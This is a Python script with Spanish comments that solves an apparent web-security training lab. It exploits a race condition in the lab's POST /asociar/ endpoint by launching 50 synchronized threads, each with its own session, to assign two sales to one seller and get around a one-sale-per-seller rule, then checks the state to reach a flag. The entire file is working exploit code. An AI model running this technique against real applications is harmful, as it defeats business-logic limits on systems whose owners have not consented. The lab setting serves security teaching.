#!/usr/bin/env python3
# Lab "El analista": race condition en POST /asociar/.
# Hay que asociar las 4 ventas usando solo 3 vendedores (uno queda con 2).
# La regla "un vendedor = una venta" se rompe mandando dos asociaciones al mismo
# vendedor a la vez: las dos leen "vendedor libre" antes de que se marque usado.
# La venta 1 ya viene asociada al vendedor 1, asi que corro la carrera sobre el 2
# (ventas 2 y 3) y cierro con la venta 4 al vendedor 3.

import requests
import threading

BASE = "https://PEGAR_URL_DEL_LAB.softwareseguro.com.ar"
CF_CLEARANCE = "PEGAR_COOKIE_CF_CLEARANCE"


def nueva_sesion():
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"})
    s.cookies.update({"cf_clearance": CF_CLEARANCE})
    return s


def asociar(s, venta, vendedor):
    return s.post(f"{BASE}/asociar/",
                  json={"id_venta": venta, "id_vendedor": vendedor}, timeout=20).text


# Carrera: muchas v2->s2 y v3->s2 en paralelo, todas largan al mismo tiempo.
# Cada hilo usa su propia sesion para que salgan de verdad en simultaneo.
respuestas = []
hilos = []
largar = threading.Event()


def disparar(venta):
    s = nueva_sesion()
    largar.wait()
    respuestas.append(asociar(s, venta, 2))


for _ in range(25):
    for venta in (2, 3):
        t = threading.Thread(target=disparar, args=(venta,))
        t.start()
        hilos.append(t)
largar.set()
for t in hilos:
    t.join()

exitos = sum("asociada al vendedor" in r.lower() for r in respuestas)
print(f"Asociaciones exitosas en la carrera: {exitos}")

# Cierro con la ultima venta y muestro el estado final
s = nueva_sesion()
asociar(s, 4, 3)
ventas = s.get(f"{BASE}/ventas/", timeout=20).json()["ventas"]
vendedores = s.get(f"{BASE}/vendedores/", timeout=20).json()["vendedores"]
print("ventas:", [(v["id"], v["asociada"]) for v in ventas])
print("vendedores:", [(d["id"], d["asociado"]) for d in vendedores])
print("Si quedan 4 ventas asociadas y 3 vendedores usados, el flag esta en la pagina principal.")
